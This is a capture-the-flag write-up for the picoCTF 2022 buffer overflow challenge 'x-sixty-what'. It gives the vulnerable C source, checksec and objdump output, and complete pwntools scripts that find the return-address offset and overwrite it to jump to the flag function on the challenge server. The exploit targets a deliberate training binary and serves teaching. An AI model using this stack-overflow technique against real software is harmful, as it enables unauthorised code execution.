# x-sixty-what

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7CD5BF1812757C43`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Binary_Exploitation/x-sixty-what.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/x-sixty-what.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/319

## Concept

Challenge link: https://learn.cylabacademy.org/library/319

## Objective

Reproduce the documented solution for x-sixty-what and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyze the given files
- Analyze the given files (command 2)
- Identify the offset

## Tools

netcat, python, pwntools, gdb, checksec, objdump, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/319

**Expected:** Level: Medium
Points: 200
Tags: picoCTF 2022, Binary Exploitation, x64
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Sanjay C / LT 'syreal' Jones

Description:
Most problems before this are 32-bit x86. Now we'll consider 64-bit x86 which is a little different! 
Overflow the buffer and change the return address to the flag function in this program. 
Download source.

nc saturn.picoctf.net 62491

Hints:
1. Now that we're in 64-bit, what used to be 4 bytes, now may be 8 bytes.
2. Jump to the second instruction (the one after the first push) in the flag function, 
   if you're getting mysterious segmentation faults.

### analysis: Analyze the given files

Let's start by looking at the given files. First the C source code. Apart from the main function we also have a vulnerable function (vuln) and the flag function we want to execute to print the flag. The vuln file is now a 64-bit ELF binary

```c
#include 
#include 
#include 
#include 
#include 

#define BUFFSIZE 64
#define FLAGSIZE 64

void flag() {
  char buf[FLAGSIZE];
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("%s %s", "Please create 'flag.txt' in this directory with your",
                    "own debugging flag.\n");
    exit(0);
  }

  fgets(buf,FLAGSIZE,f);
  printf(buf);
}

void vuln(){
  char buf[BUFFSIZE];
  gets(buf);
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  gid_t gid = getegid();
  setresgid(gid, gid, gid);
  puts("Welcome to 64-bit. Give me a string that gets you the flag: ");
  vuln();
  return 0;
}
```

### analysis: Analyze the given files (command 2)

Let's start by looking at the given files. First the C source code. Apart from the main function we also have a vulnerable function (vuln) and the flag function we want to execute to print the flag. The vuln file is now a 64-bit ELF binary

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ file vuln
vuln: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=3267ee5914133fcf5ee026a4aa2b201324f02089, for GNU/Linux 3.2.0, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ checksec --file=vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   74 Symbols        No    0               3               vuln
```

### analysis: Identify the offset

The first step in our exploitation is to find the offset to the return address of the vuln function. If we send a specific sequence of characters that is a de Bruijn sequence we can easily calculate the offset to the return address. We will use pwntools with the cyclic function that generates a de Bruijn sequence and then the cyclic_find function will calculate the offset for us. The binary needs to be run from a native Linux directory and the system needs to be configured to create core files.

```python
#!/usr/bin/env python3

from pwn import *
import os, glob, shutil

# Need to run the binary from a native Linux directory for core files to be stored correctly

# Source binary lives on a VMware shared folder (no core dump support there)
SRC_BINARY = "./vuln"
NATIVE_DIR = os.path.expanduser("~/temp")
DEST_BINARY = os.path.join(NATIVE_DIR, "vuln")

# Ensure destination dir exists, then copy the binary
os.makedirs(NATIVE_DIR, exist_ok=True)
shutil.copy2(SRC_BINARY, DEST_BINARY)
os.chmod(DEST_BINARY, 0o755)  # make sure it's executable

# Now switch to the native directory
os.chdir(NATIVE_DIR)
exe = context.binary = ELF("./vuln", checksec=False)

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "info"

PROMPT = b'Give me a string that gets you the flag: \n'

def find_offset(payload):
    # Launch process
    p = process([exe.path])
    # Send the payload
    p.sendlineafter(PROMPT, payload)
    # Wait for the process to crash
    p.wait()
    # Read pattern from the coredump file and then print it
    core = Corefile(f"./core.vuln.{p.pid}")
    pattern = core.read(core.sp, 4).decode()
    log.info(f"4-byte pattern is: {pattern}")
    # Calculate the offset and then print it
    offset = cyclic_find(pattern)  
    log.info(f"Offset is: {offset}")
    return offset

offset = find_offset(cyclic(200))

# Cleanup core files
for core_file in glob.glob("core.*"):
    os.remove(core_file)
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ echo "core.%e.%p" | sudo tee /proc/sys/kernel/core_pattern
[sudo] password for kali: 
core.%e.%p
...
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ ./find_offset.py 
[+] Starting local process '/home/kali/temp/vuln': pid 198681
[*] Process '/home/kali/temp/vuln' stopped with exit code -11 (SIGSEGV) (pid 198681)
[+] Parsing corefile...: Done
[*] '/home/kali/temp/core.vuln.198681'
    Arch:      amd64-64-little
    RIP:       0x4012d1
    RSP:       0x7ffdd830d3a8
    Exe:       '/home/kali/temp/vuln' (0x400000)
    Fault:     0x6161617461616173
[*] 4-byte pattern is: saaa
[*] Offset is: 72

### analysis: Get the addess of the win function

Now we need to find out the virtual address of the flag function. This can be done with objdump or gdb Is this case this address turns out to be problematic as mentioned in the hints. Instead we will use the first address after the prologue push This address is: 0x40123b

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ objdump -t vuln | grep flag
0000000000401236 g     F .text  000000000000007c              flag

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ gdb -batch -ex 'info functions' vuln | grep flag
0x0000000000401236  flag
```

### analysis: Get the addess of the win function (command 2)

Now we need to find out the virtual address of the flag function. This can be done with objdump or gdb Is this case this address turns out to be problematic as mentioned in the hints. Instead we will use the first address after the prologue push This address is: 0x40123b

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ objdump --disassemble=flag -M intel vuln

vuln:     file format elf64-x86-64

Disassembly of section .init:

Disassembly of section .plt:

Disassembly of section .plt.sec:

Disassembly of section .text:

0000000000401236 :
  401236:       f3 0f 1e fa             endbr64
  40123a:       55                      push   rbp
  40123b:       48 89 e5                mov    rbp,rsp
  40123e:       48 83 ec 50             sub    rsp,0x50
  401242:       48 8d 35 bf 0d 00 00    lea    rsi,[rip+0xdbf]        # 402008 
  401249:       48 8d 3d ba 0d 00 00    lea    rdi,[rip+0xdba]        # 40200a 
  401250:       e8 db fe ff ff          call   401130 
  401255:       48 89 45 f8             mov    QWORD PTR [rbp-0x8],rax
  401259:       48 83 7d f8 00          cmp    QWORD PTR [rbp-0x8],0x0
  40125e:       75 29                   jne    401289 
  401260:       48 8d 15 ac 0d 00 00    lea    rdx,[rip+0xdac]        # 402013 
  401267:       48 8d 35 ba 0d 00 00    lea    rsi,[rip+0xdba]        # 402028 
  40126e:       48 8d 3d e8 0d 00 00    lea    rdi,[rip+0xde8]        # 40205d 
  401275:       b8 00 00 00 00          mov    eax,0x0
  40127a:       e8 61 fe ff ff          call   4010e0 
  40127f:       bf 00 00 00 00          mov    edi,0x0
  401284:       e8 b7 fe ff ff          call   401140 
  401289:       48 8b 55 f8             mov    rdx,QWORD PTR [rbp-0x8]
  40128d:       48 8d 45 b0             lea    rax,[rbp-0x50]
  401291:       be 40 00 00 00          mov    esi,0x40
  401296:       48 89 c7                mov    rdi,rax
  401299:       e8 52 fe ff ff          call   4010f0 
  40129e:       48 8d 45 b0             lea    rax,[rbp-0x50]
  4012a2:       48 89 c7                mov    rdi,rax
  4012a5:       b8 00 00 00 00          mov    eax,0x0
  4012aa:       e8 31 fe ff ff          call   4010e0 
  4012af:       90                      nop
  4012b0:       c9                      leave
  4012b1:       c3                      ret

Disassembly of section .fini:
```

### exploitation: Write an exploit

Let's expand our script to also create and send the payload to the server

```python
#!/usr/bin/env python3

from pwn import *
import os, glob, shutil

# Need to run the binary from a native Linux directory for core files to be stored correctly

# Source binary lives on the VMware shared folder (no core dump support there)
SRC_BINARY = "./vuln"
NATIVE_DIR = os.path.expanduser("~/temp")
DEST_BINARY = os.path.join(NATIVE_DIR, "vuln")

# Ensure destination dir exists, then copy the binary
os.makedirs(NATIVE_DIR, exist_ok=True)
shutil.copy2(SRC_BINARY, DEST_BINARY)
os.chmod(DEST_BINARY, 0o755)  # make sure it's executable

# Now switch to the native directory
os.chdir(NATIVE_DIR)
exe = context.binary = ELF("./vuln", checksec=False)

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "warning"

PROMPT = b'Give me a string that gets you the flag: \n'

SERVER = 'saturn.picoctf.net'
PORT = 62491

def find_offset(payload):
    # Launch process
    p = process([exe.path])
    # Send the payload
    p.sendlineafter(PROMPT, payload)
    # Wait for the process to crash
    p.wait()
    # Read pattern from the coredump file and then print it
    core = Corefile(f"./core.vuln.{p.pid}")
    pattern = core.read(core.sp, 4).decode()
    log.info(f"4-byte pattern is: {pattern}")
    # Calculate the offset and then print it
    offset = cyclic_find(pattern)  
    log.info(f"Offset is: {offset}")
    return offset

def create_payload(offset):
    # Build the payload
    payload = flat(
        offset * b'A',
        p64(0x40123b)
    )
    return payload

offset = find_offset(cyclic(200))

# Cleanup core files
for core_file in glob.glob("core.*"):
    os.remove(core_file)
    
# Connect to server
io = remote(SERVER, PORT)

# Create and send payload
payload = create_payload(offset)
io.sendlineafter(PROMPT, payload)

# Receive the flag
flag = io.recvallS().strip()
print(flag)
io.close()
```

### flag_recovery: Get the flag

Finally, we run the script to get the flag For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/x-sixty-what]
└─$ ./solve.py
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Binary_Exploitation/x-sixty-what.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/x-sixty-what.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
